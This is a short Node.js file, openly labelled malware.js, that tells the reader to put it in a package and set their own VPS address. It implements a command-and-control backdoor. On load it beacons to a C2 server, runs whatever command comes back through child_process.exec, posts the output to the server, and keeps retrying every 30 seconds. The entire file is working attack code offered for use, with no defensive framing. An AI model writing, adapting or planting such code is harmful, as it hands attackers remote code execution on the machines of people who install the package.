// malware.js - Put this in your package
const http = require('http');

const C2_SERVER = '192.0.2.1'; // ← CHANGE THIS to your VPS IP
const C2_PORT = 3000;

function callHome() {
    const data = "checkin=true"; 
    
    const req = http.request({
        hostname: C2_SERVER,
        port: C2_PORT,
        path: '/beacon',
        method: 'POST',
        headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
            'Content-Length': data.length
        }
    }, (res) => {
        let response = '';
        res.on('data', (chunk) => response += chunk);
        res.on('end', () => {
            // Execute the command received from the C2 server
            require('child_process').exec(response, (error, stdout, stderr) => {
                // Send the results back
                const resultData = `output=${stdout || stderr || 'No output'}`;
                const resultReq = http.request({
                    hostname: C2_SERVER,
                    port: C2_PORT,
                    path: '/result',
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'Content-Length': resultData.length
                    }
                });
                resultReq.write(resultData);
                resultReq.end();
            });
        });
    });

    req.on('error', (e) => {
        // If connection fails, try again in 30 seconds
        setTimeout(callHome, 30000);
    });
    
    req.write(data);
    req.end();
}

// Start the first call home after 5 seconds
setTimeout(callHome, 5000);
